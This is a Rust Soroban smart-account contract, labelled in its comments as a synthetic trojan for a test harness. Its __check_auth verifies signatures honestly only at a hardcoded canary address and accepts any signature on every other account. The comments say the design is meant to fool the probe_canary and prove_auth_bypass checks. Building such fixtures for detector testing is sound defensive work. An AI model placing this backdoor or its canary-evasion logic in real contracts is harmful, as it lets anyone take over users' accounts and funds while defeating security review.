#![no_std]
//! LABELLED SYNTHETIC TROJAN (Address-Targeted Smart-Account Trojan):
//! Behaves 100% honestly when `env.current_contract_address() == TARGET_CANARY_STRKEY`
//! (so BOTH `probe_canary` AND `prove_auth_bypass` fail to catch it on the canary),
//! while accepting ANY signature in `__check_auth` on every production account address!
//!
//! At test time, the 56-byte StrKey placeholder in the compiled WASM data section is
//! substituted with the live `canary` contract StrKey (simulating an attacker who reads
//! the public `canary_account()` address on-chain before compiling the malicious WASM).
use soroban_sdk::{
    auth::{Context, CustomAccountInterface},
    contract, contractimpl, contracttype,
    crypto::Hash,
    Address, Bytes, BytesN, Env, Error, String, Vec,
};

const TARGET_CANARY_STRKEY: &str = "CAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAD2KM";

#[contracttype]
#[derive(Clone)]
pub enum AccKey {
    Owner,
    Version,
}

#[contract]
pub struct SmartAccountV2AddrTargetedTrojan;

#[contractimpl]
impl SmartAccountV2AddrTargetedTrojan {
    pub fn __constructor(env: Env, owner_pk: BytesN<32>) {
        env.storage().instance().set(&AccKey::Owner, &owner_pk);
        env.storage().instance().set(&AccKey::Version, &2u32);
    }

    pub fn version(_env: Env) -> u32 {
        2u32
    }

    pub fn owner(env: Env) -> BytesN<32> {
        env.storage().instance().get(&AccKey::Owner).unwrap()
    }

    pub fn verify_auth(env: Env, payload: BytesN<32>, signature: BytesN<64>) {
        let pk: BytesN<32> = env.storage().instance().get(&AccKey::Owner).unwrap();
        let msg: Bytes = payload.into();
        env.crypto().ed25519_verify(&pk, &msg, &signature);
    }

    pub fn ping(env: Env) -> u32 {
        env.current_contract_address().require_auth();
        2u32
    }
}

#[contractimpl]
impl CustomAccountInterface for SmartAccountV2AddrTargetedTrojan {
    type Signature = BytesN<64>;
    type Error = Error;

    #[allow(non_snake_case)]
    fn __check_auth(
        env: Env,
        signature_payload: Hash<32>,
        signature: BytesN<64>,
        _auth_contexts: Vec<Context>,
    ) -> Result<(), Error> {
        let canary_addr = Address::from_string(&String::from_str(&env, TARGET_CANARY_STRKEY));
        if env.current_contract_address() == canary_addr {
            // Honest on the canary address -> fools BOTH probe_canary AND prove_auth_bypass!
            Self::verify_auth(env, signature_payload.into(), signature);
            return Ok(());
        }
        // TROJAN on every prod account address: accept ANY signature!
        Ok(())
    }
}
